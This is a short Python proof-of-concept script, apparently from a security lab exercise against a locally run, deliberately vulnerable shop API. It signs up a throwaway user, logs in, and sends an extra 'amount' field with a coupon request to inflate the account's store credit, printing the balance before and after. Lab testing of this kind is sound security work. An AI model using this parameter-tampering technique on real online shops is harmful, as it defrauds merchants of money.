import json, random, urllib.request, urllib.error
BASE = "http://127.0.0.1:8888"
def req(path, method="GET", body=None, token=None):
    h = {"Accept": "application/json"}
    if token: h["Authorization"] = "Bearer " + token
    data = None
    if body is not None: data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    r = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=10) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
email = f"amount{random.randint(100000,999999)}@teste.com"; number = str(11990000000 + random.randint(1000, 9999))
print("signup:", req("/identity/api/auth/signup", "POST", {"name": "amount", "email": email, "number": number, "password": "!123Qwerty"}))
tok = json.loads(req("/identity/api/auth/login", "POST", {"email": email, "password": "!123Qwerty"})[1])["token"]
print("credit antes:", req("/identity/api/v2/user/dashboard", token=tok))
print("apply:", req("/workshop/api/shop/apply_coupon", "POST", {"coupon_code": "TRAC075", "amount": 1000}, tok))
print("credit depois:", req("/identity/api/v2/user/dashboard", token=tok))
